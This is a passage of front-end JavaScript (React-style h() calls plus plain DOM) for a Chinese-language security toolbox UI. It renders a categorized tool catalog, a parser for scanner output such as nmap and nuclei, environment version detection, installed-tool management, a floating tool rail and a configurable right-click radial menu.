        { id: "cat", label: "分类目录", icon: "folder" },
        { id: "search", label: "搜索工具", icon: "search" },
        { id: "parse", label: "输出解析", icon: "code" },
        { id: "env", label: "环境检测", icon: "cpu" },
        { id: "installed", label: "已装管理", icon: "trash" }
      ];

      return h("div", { style: { display: "flex", flexDirection: "column", gap: "14px" } },
        // 顶部使用进度条
        h("div", { className: "sh-card", style: { display: "flex", alignItems: "center", justifyContent: "space-between", gap: "14px", flexWrap: "wrap", padding: "12px 14px" } },
          h("div", { style: { display: "flex", alignItems: "center", gap: "12px", flex: 1, minWidth: "220px" } },
            h("span", { className: "sh-icon-box" }, shSvg("wrench", 16)),
            h("div", { style: { flex: 1, minWidth: "140px" } },
              h("div", { style: { display: "flex", alignItems: "center", justifyContent: "space-between", fontSize: "12px", marginBottom: "5px" } },
                h("span", { style: { fontWeight: 700, color: "var(--sh-fg)" } }, "工具感知进度"),
                h("span", { style: { color: "var(--sh-muted)", fontFamily: "var(--sh-mono)" } }, usedCount + " / " + tools.length + " (" + usedPct + "%)")
              ),
              h("div", { className: "sh-progress" },
                h("div", { className: "sh-progress-fill", style: { width: usedPct + "%" } })
              )
            )
          ),
          h("button", {
            className: "sh-btn sh-btn-sm " + (onlyUsed ? "sh-btn-soft" : ""),
            onClick: function () { setOnlyUsed(!onlyUsed); }
          }, shSvg("filter", 12), onlyUsed ? "仅看已用 · 开" : "仅看已用")
        ),

        // 二级切换条
        h("div", { style: { display: "flex", alignItems: "center", justifyContent: "space-between", gap: "10px", flexWrap: "wrap" } },
          h("div", { className: "sh-seg" },
            subTabs.map(function (t) {
              return h("button", {
                key: t.id,
                className: "sh-seg-btn" + (mode === t.id ? " is-active" : ""),
                onClick: function () { setMode(t.id); }
              }, shSvg(t.icon, 13), t.label);
            })
          ),
          mode === "cat" && categories.length ? h("button", {
            className: "sh-btn sh-btn-sm sh-btn-ghost",
            onClick: toggleAllCats
          }, shSvg(allOpen ? "chevronDown" : "chevronRight", 13), allOpen ? "收起全部" : "展开全部") : null
        ),

        error ? h("div", { className: "sh-alert sh-alert-err" }, shSvg("alert", 15), h("span", null, "云端工具库暂不可用：" + error)) : null,

        // ---- 分类目录 ----
        mode === "cat" ? (
          loading ? h("div", { style: { display: "flex", flexDirection: "column", gap: "10px" } },
            [1, 2, 3, 4].map(function (i) { return h("div", { key: i, className: "sh-skeleton", style: { height: "50px" } }); })
          ) : h("div", null,
            categories.map(function (cat) {
              var catTools = (cat.tools || []).filter(function (t) { return !onlyUsed || !!used[t.name]; });
              if (onlyUsed && !catTools.length) return null;
              var catUsed = 0;
              (cat.tools || []).forEach(function (t) { if (used[t.name]) catUsed++; });
              var isOpen = !!openCat[cat.id];

              return h("div", { key: cat.id, className: "sh-acc" + (isOpen ? " is-open" : "") },
                h("div", {
                  className: "sh-acc-head",
                  onClick: function () {
                    setOpenCat(function (prev) {
                      var n = Object.assign({}, prev);
                      n[cat.id] = !isOpen;
                      return n;
                    });
                  }
                },
                  h("div", { style: { display: "flex", alignItems: "center", gap: "9px", minWidth: 0 } },
                    h("span", { style: { color: "var(--sh-muted)", display: "inline-flex" } }, shSvg(isOpen ? "chevronDown" : "chevronRight", 15)),
                    h("span", { style: { fontSize: "16px", lineHeight: 1 } }, cat.icon || "🔧"),
                    h("span", { className: "sh-clamp-1", style: { fontWeight: 700, fontSize: "13.5px", color: "var(--sh-fg)" } }, cat.name || cat.id),
                    h("span", { className: "sh-pill" }, catTools.length + " 款"),
                    catUsed ? h("span", { className: "sh-pill sh-pill-ok" }, "已用 " + catUsed) : null
                  ),
                  h("span", { style: { fontSize: "11.5px", color: "var(--sh-muted)" } }, isOpen ? "收起" : "展开")
                ),
                isOpen ? h("div", { className: "sh-acc-body" },
                  h("div", { className: "sh-grid-tools" }, catTools.map(renderToolCard))
                ) : null
              );
            })
          )
        ) : null,

        // ---- 搜索工具 ----
        mode === "search" ? h("div", { style: { display: "flex", flexDirection: "column", gap: "12px" } },
          h("div", { style: { display: "flex", alignItems: "center", gap: "10px", flexWrap: "wrap" } },
            h("div", { className: "sh-input-wrap" },
              h("span", { className: "sh-input-icon" }, shSvg("search", 14)),
              h("input", {
                className: "sh-input",
                value: search,
                onChange: function (e) { setSearch(e.target.value); },
                placeholder: "搜索工具名称或功能描述（共 " + tools.length + " 款）…"
              }),
              search ? h("button", { className: "sh-input-clear", onClick: function () { setSearch(""); } }, shSvg("close", 13)) : null
            ),
            h("span", { className: "sh-pill" },
              filteredTools.length + " 款匹配" + (filteredTools.length > 80 ? "（显示前 80）" : "")
            )
          ),
          filteredTools.length
            ? h("div", { className: "sh-grid-tools" }, filteredTools.slice(0, 80).map(renderToolCard))
            : h("div", { className: "sh-card", style: { textAlign: "center", padding: "30px", color: "var(--sh-muted)" } }, "没有匹配的工具")
        ) : null,

        // ---- 输出解析 ----
        mode === "parse" ? h("div", { className: "sh-card", style: { display: "flex", flexDirection: "column", gap: "12px" } },
          h("div", { style: { display: "flex", alignItems: "center", gap: "10px", flexWrap: "wrap" } },
            h("span", { style: { fontWeight: 700, fontSize: "13.5px" } }, "扫描工具输出结构化解析"),
            h("select", {
              className: "sh-select",
              value: parseTool,
              onChange: function (e) { setParseTool(e.target.value); },
              style: { width: "160px", marginLeft: "auto" }
            }, ["nmap", "nuclei", "subfinder", "amass", "httpx", "ffuf", "dirsearch", "gobuster"].map(function (t) {
              return h("option", { key: t, value: t }, t);
            })),
            h("button", { className: "sh-btn sh-btn-primary", onClick: doParse }, shSvg("bolt", 13), "开始解析")
          ),
          extraMsg ? h("div", { className: "sh-alert sh-alert-" + extraMsg.kind }, extraMsg.text) : null,
          h("textarea", {
            className: "sh-textarea",
            rows: 8,
            value: raw,
            onChange: function (e) { setRaw(e.target.value); },
            placeholder: "粘贴 " + parseTool + " 的原始输出文本…"
          }),
          parsed ? h("div", { style: { display: "flex", flexDirection: "column", gap: "6px" } },
            h("div", { style: { display: "flex", alignItems: "center", justifyContent: "space-between" } },
              h("span", { className: "sh-pill sh-pill-ok" }, "解析结果 JSON"),
              h("button", {
                className: "sh-btn sh-btn-sm",
                onClick: function () { shCopyText(JSON.stringify(parsed, null, 2), "已复制解析 JSON"); }
              }, shSvg("copy", 12), "复制 JSON")
            ),
            h("pre", { className: "sh-pre", style: { maxHeight: "340px", overflowY: "auto" } }, JSON.stringify(parsed, null, 2))
          ) : null
        ) : null,

        // ---- 环境检测 ----
        mode === "env" ? h("div", { className: "sh-card", style: { display: "flex", flexDirection: "column", gap: "12px" } },
          h("div", { style: { display: "flex", alignItems: "center", justifyContent: "space-between", flexWrap: "wrap", gap: "10px" } },
            h("div", null,
              h("div", { style: { fontWeight: 700, fontSize: "13.5px" } }, "本地环境工具版本探测"),
              h("div", { style: { fontSize: "12px", color: "var(--sh-muted)" } }, "自动检测 PATH 中已安装的安全工具及版本号")
            ),
            h("button", { className: "sh-btn sh-btn-primary", onClick: doEnv, disabled: envLoading },
              shSvg(envLoading ? "refresh" : "cpu", 13, envLoading ? { className: "sh-spin" } : undefined),
              envLoading ? "正在探测…" : "开始版本检测"
            )
          ),
          env && env.ok ? h("div", { style: { display: "flex", flexDirection: "column", gap: "12px" } },
            h("div", { className: "sh-grid-metrics" },
              h("div", { className: "sh-card", style: { background: "var(--sh-bg)" } },
                h("div", { style: { fontSize: "11.5px", color: "var(--sh-muted)" } }, "已安装"),
                h("div", { style: { fontSize: "22px", fontWeight: 700, color: "var(--sh-ok)" } }, env.installedCount)
              ),
              h("div", { className: "sh-card", style: { background: "var(--sh-bg)" } },
                h("div", { style: { fontSize: "11.5px", color: "var(--sh-muted)" } }, "检测总数"),
                h("div", { style: { fontSize: "22px", fontWeight: 700, color: "var(--sh-fg)" } }, env.checked)
              ),
              h("div", { className: "sh-card", style: { background: "var(--sh-bg)" } },
                h("div", { style: { fontSize: "11.5px", color: "var(--sh-muted)" } }, "识别版本号"),
                h("div", { style: { fontSize: "22px", fontWeight: 700, color: "var(--sh-info)" } }, env.versionedCount)
              )
            ),
            h("div", { className: "sh-grid-tools" },
              (env.results || []).filter(function (r) { return r.found; }).map(function (r) {
                return h("div", {
                  key: r.tool,
                  className: "sh-card",
                  style: { padding: "9px 12px", display: "flex", alignItems: "center", justifyContent: "space-between", gap: "8px", background: "var(--sh-bg)" }
                },
                  h("span", { style: { fontWeight: 700, fontSize: "12.5px" } }, r.tool),
                  h("span", { className: "sh-pill sh-pill-ok", style: { fontFamily: "var(--sh-mono)" } }, r.version || "installed")
                );
              })
            )
          ) : null
        ) : null,

        // ---- 已装管理 ----
        mode === "installed" ? h("div", { className: "sh-card", style: { display: "flex", flexDirection: "column", gap: "12px" } },
          h("div", { style: { display: "flex", gap: "8px", flexWrap: "wrap", alignItems: "center" } },
            h("div", { className: "sh-input-wrap" },
              h("span", { className: "sh-input-icon" }, shSvg("wrench", 14)),
              h("input", {
                className: "sh-input",
                value: recName,
                onChange: function (e) { setRecName(e.target.value); },
                onKeyDown: function (e) { if (e.key === "Enter") doRecordInstall(); },
                placeholder: "手动记录已安装的工具名…"
              })
            ),
            h("button", { className: "sh-btn sh-btn-primary", onClick: doRecordInstall }, shSvg("check", 13), "记录已安装")
          ),
          extraMsg ? h("div", { className: "sh-alert sh-alert-" + extraMsg.kind }, extraMsg.text) : null,
          installed && installed.ok ? (
            installed.count === 0
              ? h("div", { style: { textAlign: "center", padding: "28px", color: "var(--sh-muted)" } }, "暂无已安装工具记录")
              : h("div", { className: "sh-grid-tools" },
                  (installed.tools || []).map(function (t) {
                    return h("div", {
                      key: t.name,
                      className: "sh-card",
                      style: { padding: "10px 12px", display: "flex", alignItems: "center", gap: "8px", background: "var(--sh-bg)" }
                    },
                      h("span", { className: "sh-clamp-1", style: { fontWeight: 700, fontSize: "12.5px", flex: 1 } }, t.name),
                      h("button", { className: "sh-btn sh-btn-danger sh-btn-sm", onClick: function () { doUninstall(t.name); } },
                        shSvg("trash", 11), "移除"
                      )
                    );
                  })
                )
          ) : null
        ) : null,

        // ---- 安装脚本模态框 ----
        scriptModal ? h(CodePreviewModal, {
          icon: "terminal",
          title: scriptModal.name + " · 安装脚本",
          subtitle: scriptModal.components && scriptModal.components.length ? (scriptModal.components.length + " 个组件") : "Bash",
          loading: scriptModal.loading,
          loadingText: "正在生成安装脚本…",
          error: scriptModal.error,
          content: scriptModal.content,
          downloadName: String(scriptModal.name || "tool").replace(/[^a-zA-Z0-9_-]/g, "_") + "-install.sh",
          downloadMime: "text/x-shellscript;charset=utf-8",
          downloadLabel: "下载 .sh",
          extraTop: (scriptModal.desc || (scriptModal.components && scriptModal.components.length)) ? h("div", { style: { marginBottom: "12px", display: "flex", flexDirection: "column", gap: "6px" } },
            scriptModal.desc ? h("div", { style: { fontSize: "12.5px", color: "var(--sh-fg-2)" } }, scriptModal.desc) : null,
            scriptModal.components && scriptModal.components.length ? h("div", { style: { display: "flex", flexWrap: "wrap", gap: "5px" } },
              scriptModal.components.map(function (c, i) {
                var cname = (typeof c === "string") ? c : (c.name || c.id || ("组件 " + (i + 1)));
                return h("span", { key: cname + i, className: "sh-pill sh-pill-info" }, cname);
              })
            ) : null
          ) : null,
          onClose: function () { setScriptModal(null); }
        }) : null
      );
    };

    // =====================================================================
    // 右侧常驻悬浮工具栏（纯 DOM + --sh-* 设计令牌 + 已修复 .json() bug）
    // =====================================================================
    function mountToolRailDom() {
      if (document.getElementById("shenghao-tool-rail")) return;
      shEnsureBaseCss();

      var usedMap = {};
      var categories = [];
      var allTools = [];
      var searchQuery = "";
      var onlyUsed = false;

      var COLLAPSE_KEY = "shenghao-toolrail-collapsed";
      var CAT_KEY = "shenghao-toolrail-activecat";
      function storeGet(key) { try { return window.localStorage.getItem(key); } catch (e) { return null; } }
      function storeSet(key, val) { try { window.localStorage.setItem(key, val); } catch (e) {} }
      var activeCat = storeGet(CAT_KEY) || "";

      var rail = document.createElement("div");
      rail.id = "shenghao-tool-rail";

      // 折叠触发按钮
      var trigger = document.createElement("button");
      trigger.type = "button";
      trigger.className = "sh-rail-trigger";
      trigger.title = "展开生蚝工具栏";
      trigger.innerHTML = shSvgHtml("toolbox", 17) + '<span class="sh-rail-badge" id="sh-rail-mini-count">0</span>';

      // 展开面板
      var panel = document.createElement("div");
      panel.className = "sh-rail-panel";
      panel.style.display = "none";

      // 头部
      var head = document.createElement("div");
      head.className = "sh-rail-head";
      var titleWrap = document.createElement("div");
      titleWrap.style.cssText = "display:flex;align-items:center;gap:6px;min-width:0;";
      titleWrap.innerHTML = '<span style="color:var(--sh-accent);display:inline-flex;">' + shSvgHtml("toolbox", 15) + '</span>' +
        '<span style="font-weight:700;font-size:12.5px;">工具箱</span>' +
        '<span class="sh-pill sh-pill-accent" id="sh-rail-count">0/0</span>';
      var collapseBtn = document.createElement("button");
      collapseBtn.type = "button";
      collapseBtn.className = "sh-btn sh-btn-ghost sh-btn-icon-sm";
      collapseBtn.title = "收起工具栏";
      collapseBtn.innerHTML = shSvgHtml("close", 13);
      head.appendChild(titleWrap);
      head.appendChild(collapseBtn);
      panel.appendChild(head);

      // 搜索 & 筛选
      var controls = document.createElement("div");
      controls.className = "sh-rail-controls";
      var searchWrap = document.createElement("div");
      searchWrap.className = "sh-input-wrap";
      searchWrap.style.minWidth = "0";
      var sIcon = document.createElement("span");
      sIcon.className = "sh-input-icon";
      sIcon.innerHTML = shSvgHtml("search", 13);
      var searchInput = document.createElement("input");
      searchInput.type = "text";
      searchInput.className = "sh-input";
      searchInput.placeholder = "搜索工具名 / 简介…";
      searchInput.style.cssText = "padding:6px 10px 6px 28px;font-size:11.5px;";
      searchWrap.appendChild(sIcon);
      searchWrap.appendChild(searchInput);

      var filterRow = document.createElement("div");
      filterRow.style.cssText = "display:flex;gap:4px;";
      var fAll = document.createElement("button");
      fAll.type = "button";
      fAll.className = "sh-seg-btn is-active";
      fAll.textContent = "全部";
      fAll.style.flex = "1";
      fAll.style.justifyContent = "center";
      var fUsed = document.createElement("button");
      fUsed.type = "button";
      fUsed.className = "sh-seg-btn";
      fUsed.textContent = "已用";
      fUsed.style.flex = "1";
      fUsed.style.justifyContent = "center";
      var seg = document.createElement("div");
      seg.className = "sh-seg";
      seg.style.cssText = "display:flex;width:100%;";
      seg.appendChild(fAll);
      seg.appendChild(fUsed);
      filterRow.appendChild(seg);

      controls.appendChild(searchWrap);
      controls.appendChild(filterRow);
      panel.appendChild(controls);

      var listWrap = document.createElement("div");
      listWrap.className = "sh-rail-list sh-scroll";
      panel.appendChild(listWrap);

      // 悬浮提示
      var tooltip = document.getElementById("shenghao-tool-tip");
      if (!tooltip) {
        tooltip = document.createElement("div");
        tooltip.id = "shenghao-tool-tip";
        document.body.appendChild(tooltip);
      }
      function showTip(el, text) {
        if (!text) return;
        tooltip.textContent = text;
        tooltip.style.display = "block";
        var r = el.getBoundingClientRect();
        var tipW = tooltip.offsetWidth || 180;
        var tipH = tooltip.offsetHeight || 40;
        var x = r.left - tipW - 10;
        if (x < 6) x = r.right + 10;
        var y = r.top;
        var vh = window.innerHeight || document.documentElement.clientHeight || 800;
        if (y + tipH > vh - 8) y = vh - tipH - 8;
        if (y < 8) y = 8;
        tooltip.style.left = x + "px";
        tooltip.style.top = y + "px";
      }
      function hideTip() { tooltip.style.display = "none"; }

      function updateCounts() {
        var used = 0;
        allTools.forEach(function (t) { if (usedMap[t.name]) used++; });
        var fullCount = panel.querySelector("#sh-rail-count");
        if (fullCount) fullCount.textContent = used + "/" + allTools.length;
        var miniCount = trigger.querySelector("#sh-rail-mini-count");
        if (miniCount) miniCount.textContent = String(used);
      }

      function renderPanel() {
        listWrap.innerHTML = "";
        var q = searchQuery.trim().toLowerCase();
        if (activeCat && !categories.some(function (c) { return c.name === activeCat; })) activeCat = "";

        var matchedAny = false;
        categories.forEach(function (cat) {
          var tools = cat.tools || [];
          var filtered = tools.filter(function (t) {
            if (onlyUsed && !usedMap[t.name]) return false;
            if (!q) return true;
            return (t.name && String(t.name).toLowerCase().indexOf(q) >= 0) ||
                   (t.desc && String(t.desc).toLowerCase().indexOf(q) >= 0);
          });
          if ((q || onlyUsed) && !filtered.length) return;

          var isOpen = (q || onlyUsed) ? true : (activeCat ? cat.name === activeCat : false);
          var catHead = document.createElement("div");
          catHead.className = "sh-rail-cat-head" + (isOpen && !q ? " is-open" : "");
          var left = document.createElement("span");
          left.style.cssText = "display:inline-flex;align-items:center;gap:5px;min-width:0;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;";
          left.innerHTML = '<span>' + (cat.icon || "🔧") + '</span><span>' + String(cat.name || "") + '</span>';
          var right = document.createElement("span");
          right.style.cssText = "display:inline-flex;align-items:center;gap:4px;font-size:10.5px;color:var(--sh-muted);flex:none;";
          right.innerHTML = '<span>' + filtered.length + '</span>' + shSvgHtml(isOpen ? "chevronDown" : "chevronRight", 12);
          catHead.appendChild(left);
          catHead.appendChild(right);

          var catBody = document.createElement("div");
          catBody.style.display = isOpen ? "block" : "none";
          catBody.style.paddingBottom = "4px";

          catHead.onclick = function () {
            var open = catBody.style.display !== "none";
            catBody.style.display = open ? "none" : "block";
            if (!q && !onlyUsed) {
              activeCat = open ? "" : cat.name;
              storeSet(CAT_KEY, activeCat);
            }
            renderPanel();
          };

          filtered.forEach(function (t) {
            var isUsed = !!usedMap[t.name];
            var it = document.createElement("div");
            it.className = "sh-rail-item" + (isUsed ? " is-used" : "");
            var nameSpan = document.createElement("span");
            nameSpan.style.cssText = "overflow:hidden;text-overflow:ellipsis;white-space:nowrap;";
            nameSpan.textContent = t.name;
            it.appendChild(nameSpan);
            if (isUsed) {
              var ck = document.createElement("span");
              ck.style.cssText = "display:inline-flex;flex:none;";
              ck.innerHTML = shSvgHtml("check", 12);
              it.appendChild(ck);
            }
            var tip = t.desc || t.name;
            it.onmouseenter = function () { showTip(it, tip); };
            it.onmouseleave = hideTip;
            it.onclick = function () {
              // 修复原 .json() bug：fetchJson 已返回解析后的 JSON 对象
              fetchJson("/shenghao/tools/record", {
                method: "POST",
                headers: { "content-type": "text/plain" },
                body: JSON.stringify({ name: t.name })
              }).then(function (d) {
                if (d && d.ok) {
                  usedMap[t.name] = true;
                  shLog("标记工具", t.name);
                  emitToolsChanged();
                  shNotify("已标记使用「" + t.name + "」", "ok", 1800);
                  renderPanel();
                } else {
                  shNotify("标记失败：" + ((d && d.error) || "未知错误"), "err");
                }
              }).catch(function () {});
            };
            catBody.appendChild(it);
          });

          listWrap.appendChild(catHead);
          listWrap.appendChild(catBody);
          matchedAny = true;
        });

        updateCounts();

        if (!matchedAny) {
          var empty = document.createElement("div");
          empty.textContent = onlyUsed ? "暂无已用工具" : "无匹配工具";
          empty.style.cssText = "font-size:11.5px;color:var(--sh-muted);padding:18px 8px;text-align:center;";
          listWrap.appendChild(empty);
        }
      }

      function setPanelOpen(open) {
        panel.style.display = open ? "flex" : "none";
        trigger.style.display = open ? "none" : "inline-flex";
        storeSet(COLLAPSE_KEY, open ? "open" : "collapsed");
      }

      trigger.onclick = function () { setPanelOpen(true); };
      collapseBtn.onclick = function () { setPanelOpen(false); hideTip(); };
      searchInput.oninput = function () { searchQuery = searchInput.value; renderPanel(); };
      fAll.onclick = function () { onlyUsed = false; fAll.className = "sh-seg-btn is-active"; fUsed.className = "sh-seg-btn"; renderPanel(); };
      fUsed.onclick = function () { onlyUsed = true; fUsed.className = "sh-seg-btn is-active"; fAll.className = "sh-seg-btn"; renderPanel(); };

      rail.appendChild(trigger);
      rail.appendChild(panel);
      document.body.appendChild(rail);

      if (storeGet(COLLAPSE_KEY) === "open") setPanelOpen(true);

      function loadCatalog() {
        fetchJson("/shenghao/tools").then(function (d) {
          if (d && d.ok && Array.isArray(d.categories)) {
            categories = d.categories;
            usedMap = (d.used && d.used.tools) || {};
            allTools = [];
            categories.forEach(function (c) { (c.tools || []).forEach(function (t) { allTools.push(t); }); });
            renderPanel();
          }
        }).catch(function () {});
      }

      loadCatalog();
      document.addEventListener("shenghao-tools-changed", loadCatalog);
    }

    // =====================================================================
    // 错误边界
    // =====================================================================
    var ErrorBoundary = react.Component ? (function () {
      var C = function (props) { this.state = { err: null }; this.props = props; };
      C.prototype = Object.create((react.Component && react.Component.prototype) || null);
      C.prototype.constructor = C;
      C.prototype.componentDidCatch = function (err) { this.setState({ err: String((err && err.message) || err) }); };
      C.prototype.render = function () {
        if (this.state && this.state.err) {
          return h("div", { className: "sh-alert sh-alert-err", style: { flexDirection: "column", alignItems: "flex-start" } },
            h("div", { style: { fontWeight: 700, display: "flex", alignItems: "center", gap: "6px" } }, shSvg("alert", 15), "界面渲染出错"),
            h("pre", { className: "sh-pre", style: { width: "100%", marginTop: "6px" } }, this.state.err)
          );
        }
        return this.props.children;
      };
      return C;
    })() : null;

    // =====================================================================
    // 主工作台面板（WorkbenchPanel）
    // =====================================================================
    // ==================== 自定义轮盘（工作台第 4 个标签页 · React 版） ====================
    var RadialTab = function () {
      var listPair = react.useState(shRadialConfigGet()); var list = listPair[0]; var setList = listPair[1];
      var editingPair = react.useState(-1); var editing = editingPair[0]; var setEditing = editingPair[1];
      var editLabelPair = react.useState(""); var editLabel = editLabelPair[0]; var setEditLabel = editLabelPair[1];
      var editPromptPair = react.useState(""); var editPrompt = editPromptPair[0]; var setEditPrompt = editPromptPair[1];
      var newLabelPair = react.useState(""); var newLabel = newLabelPair[0]; var setNewLabel = newLabelPair[1];
      var newPromptPair = react.useState(""); var newPrompt = newPromptPair[0]; var setNewPrompt = newPromptPair[1];

      var refresh = function () { setList(shRadialConfigGet()); };
      react.useEffect(function () {
        var onCfg = function () { setList(shRadialConfigGet()); };
        document.addEventListener("shenghao-settings-changed", onCfg);
        return function () { document.removeEventListener("shenghao-settings-changed", onCfg); };
      }, []);

      var save = function (next) { shRadialConfigSave(next); setList(shRadialConfigGet()); };
      var move = function (idx, dir) {
        var next = shRadialConfigGet();
        var j = idx + dir;
        if (j < 0 || j >= next.length) return;
        var tmp = next[idx]; next[idx] = next[j]; next[j] = tmp;
        setEditing(-1);
        save(next);
      };
      var removeAt = function (idx) {
        var next = shRadialConfigGet();
        if (next.length <= 1) { shNotify("至少保留一个扇区（可用「恢复默认轮盘」重置）", "warn", 2400); return; }
        var meta = shRadialConfigMeta(next[idx]);
        next.splice(idx, 1);
        setEditing(-1);
        save(next);
        shNotify("已从轮盘移除「" + meta.label + "」", "ok", 1600);
      };
      var addItem = function (item) {
        if (shRadialAddItem(item)) { refresh(); return true; }
        return false;
      };
      var reset = function () {
        shRadialConfigSave(null);
        refresh();
        setEditing(-1);
        shNotify("已恢复默认右键轮盘", "ok", 2000);
        shLog("右键轮盘", "恢复默认配置");
      };

      var btn = function (txt, cls, title, fn, disabled) {
        return h("button", { type: "button", className: "sh-btn sh-btn-sm " + (cls || "sh-btn-ghost"), title: title || "", disabled: !!disabled, onClick: fn }, txt);
      };
      var svgBox = function (name, size, boxSize) {
        return h("span", { className: "sh-icon-box", style: { width: boxSize + "px", height: boxSize + "px", flex: "none" } }, shSvg(name, size));
      };
      var secTitle = function (key, txt) {
        return h("div", { key: key, style: { fontSize: "11.5px", fontWeight: 700, color: "var(--sh-muted)", margin: "3px 0 0 2px", letterSpacing: "0.02em" } }, txt);
      };

      var children = [];

      // 顶部说明
      children.push(h("div", { key: "tip", style: { fontSize: "12px", color: "var(--sh-muted)", lineHeight: 1.65 } },
        "在任意非输入区域", h("b", null, "按住右键"), "弹出圆盘，滑到扇区", h("b", null, "松手"), "即执行（Shift+右键 或 输入框内保留系统菜单）。工具作用于当前", h("b", null, "选中文本"), "，未选中时自动读取剪贴板，结果复制到剪贴板或填入输入框。最多 ", SH_RADIAL_MAX, " 个扇区。"
      ));

      // 1. 当前扇区
      var isDefault = shLoadSettings().radialItems == null;
      var headLeft = h("div", { style: { display: "flex", alignItems: "center", gap: "6px", flexWrap: "wrap" } },
        h("span", { style: { fontWeight: 700, fontSize: "13px" } }, "当前扇区"),
        h("span", { className: "sh-pill", style: { fontFamily: "var(--sh-mono)" } }, list.length + " / " + SH_RADIAL_MAX),
        h("span", { className: "sh-pill " + (isDefault ? "sh-pill-accent" : "sh-pill-ok") }, isDefault ? "默认配置" : "自定义")
      );
      children.push(h("div", { key: "head", style: { display: "flex", alignItems: "center", justifyContent: "space-between", gap: "8px" } },
        headLeft,
        btn("恢复默认轮盘", "sh-btn-soft", "清空自定义，回到 9 扇区默认轮盘", reset)
      ));
      children.push(h("div", { key: "cur", className: "sh-set-group" },
        list.length === 0
          ? h("div", { key: "empty", style: { padding: "14px", color: "var(--sh-muted)", fontSize: "12px" } }, "轮盘为空（将使用默认扇区）")
          : list.map(function (c, idx) {
            c = c || {};
            var meta = shRadialConfigMeta(c);
            if (editing === idx && c.type === "prompt") {
              return h("div", { key: idx, className: "sh-set-row", style: { flexDirection: "column", alignItems: "stretch", gap: "6px", padding: "9px 10px" } },
                h("input", { className: "sh-input", value: editLabel, placeholder: "扇区名称", onChange: function (e) { setEditLabel(e.target.value); } }),
                h("textarea", { className: "sh-textarea", rows: 3, value: editPrompt, placeholder: "提示词内容，支持 {sel} 占位符", onChange: function (e) { setEditPrompt(e.target.value); } }),
                h("div", { style: { display: "flex", gap: "6px", justifyContent: "flex-end" } },
                  btn("取消", "sh-btn-ghost", "", function () { setEditing(-1); }),
                  btn("保存", "sh-btn-primary", "", function () {
                    var np = String(editPrompt || "").trim();
                    if (!np) { shNotify("提示词不能为空", "warn", 2000); return; }
                    var next = shRadialConfigGet();
                    var it = next[idx] || {};
                    it.label = String(editLabel || "").trim() || meta.label;
                    it.prompt = np;
                    next[idx] = it;
                    setEditing(-1);
                    save(next);
                    shNotify("提示词扇区已更新", "ok", 1800);
                  })
                )
              );
            }
            return h("div", { key: idx, className: "sh-set-row", style: { gap: "7px", padding: "7px 10px" } },
              h("span", { className: "sh-pill", style: { fontFamily: "var(--sh-mono)", minWidth: "22px", justifyContent: "center" } }, String(idx + 1)),
              svgBox(meta.icon, 13, 26),
              h("div", { style: { flex: 1, minWidth: 0 } },
                h("div", { style: { fontWeight: 600, fontSize: "12.5px", display: "flex", alignItems: "center", gap: "6px" } },
                  meta.label,
                  h("span", { className: "sh-pill" }, meta.typeLabel)
                ),
                h("div", { style: { fontSize: "11px", color: "var(--sh-muted)", whiteSpace: "nowrap", overflow: "hidden", textOverflow: "ellipsis" } }, meta.desc || "")
              ),
              h("div", { style: { display: "flex", alignItems: "center", gap: "4px", flex: "none" } },
                btn("↑", "sh-btn-ghost", "上移", function () { move(idx, -1); }, idx === 0),
                btn("↓", "sh-btn-ghost", "下移", function () { move(idx, 1); }, idx === list.length - 1),
                c.type === "prompt" ? btn("编辑", "sh-btn-ghost", "编辑提示词", function () {
                  var it = shRadialConfigGet()[idx] || {};
                  setEditing(idx);
                  setEditLabel(it.label || "");
                  setEditPrompt(it.prompt || "");
                }) : null,
                btn("删除", "sh-btn-danger", "从轮盘移除", function () { removeAt(idx); })
              )
            );
          })
      ));

      // 2. 实用工具目录（渗透 / 逆向 / 提示词）
      children.push(secTitle("cat-title", "添加实用工具（渗透 / 逆向 / 提示词）— 点击卡片加入轮盘"));
      SH_RADIAL_GROUPS.forEach(function (g) {
        var items = SH_RADIAL_ACTION_LIST.filter(function (a) { return a.group === g; });
        if (!items.length) return;
        children.push(h("div", { key: "gl-" + g, style: { fontSize: "11px", fontWeight: 700, color: "var(--sh-muted)", margin: "7px 0 0 2px" } }, g));
        children.push(h("div", { key: "grid-" + g, style: { display: "grid", gridTemplateColumns: "1fr 1fr", gap: "6px" } },
          items.map(function (a) {
            var added = shRadialIsAdded(list, { action: a.id });
            return h("div", {
              key: a.id, className: "sh-card sh-card-interactive", title: a.desc,
              style: { padding: "8px 10px", display: "flex", alignItems: "center", gap: "8px", cursor: added ? "default" : "pointer", opacity: added ? 0.55 : 1 },
              onClick: function () {
                if (added) { shNotify("「" + a.label + "」已在轮盘里", "warn", 1600); return; }
                if (addItem({ type: "action", action: a.id })) { shNotify("已添加到轮盘「" + a.label + "」", "ok", 1800); shLog("右键轮盘", "添加工具 " + a.label); }
              }
            },
              svgBox(a.icon, 14, 28),
              h("div", { style: { flex: 1, minWidth: 0 } },
                h("div", { style: { fontWeight: 600, fontSize: "12.5px" } }, a.label),
                h("div", { style: { fontSize: "11px", color: "var(--sh-muted)", lineHeight: 1.45 } }, a.desc)
              ),
              h("span", { className: "sh-pill " + (added ? "sh-pill-ok" : "sh-pill-accent"), style: { flex: "none" } }, added ? "已添加" : "＋")
            );
          })
        ));
      });

      // 3. 面板快捷扇区
      children.push(secTitle("b-title", "添加面板快捷扇区"));
      children.push(h("div", { key: "b-grid", style: { display: "grid", gridTemplateColumns: "repeat(3, 1fr)", gap: "6px" } },
        SH_RADIAL_BUILTIN_LIST.map(function (b) {
          var added = b.label === "取消" ? shRadialIsAdded(list, { action: "cancel" }) : shRadialIsAdded(list, { type: "builtin", label: b.label });
          return h("div", {
            key: b.label, className: "sh-card", title: b.desc,
            style: { padding: "7px 9px", display: "flex", alignItems: "center", gap: "7px", cursor: added ? "default" : "pointer", opacity: added ? 0.55 : 1 },
            onClick: function () {
              if (added) { shNotify("「" + b.label + "」已在轮盘里", "warn", 1600); return; }
              var item = b.label === "取消" ? { type: "action", action: "cancel" } : { type: "builtin", label: b.label };
              if (addItem(item)) shNotify("已添加到轮盘「" + b.label + "」", "ok", 1800);
            }
          },
            shSvg(b.icon, 13),
            h("span", { style: { fontWeight: 600, fontSize: "12px", flex: 1, minWidth: 0, overflow: "hidden", textOverflow: "ellipsis", whiteSpace: "nowrap" } }, b.label),
            h("span", { style: { fontSize: "11px", color: "var(--sh-muted)" } }, added ? "已添加" : "＋")
          );
        })
      ));

      // 4. 自定义提示词扇区
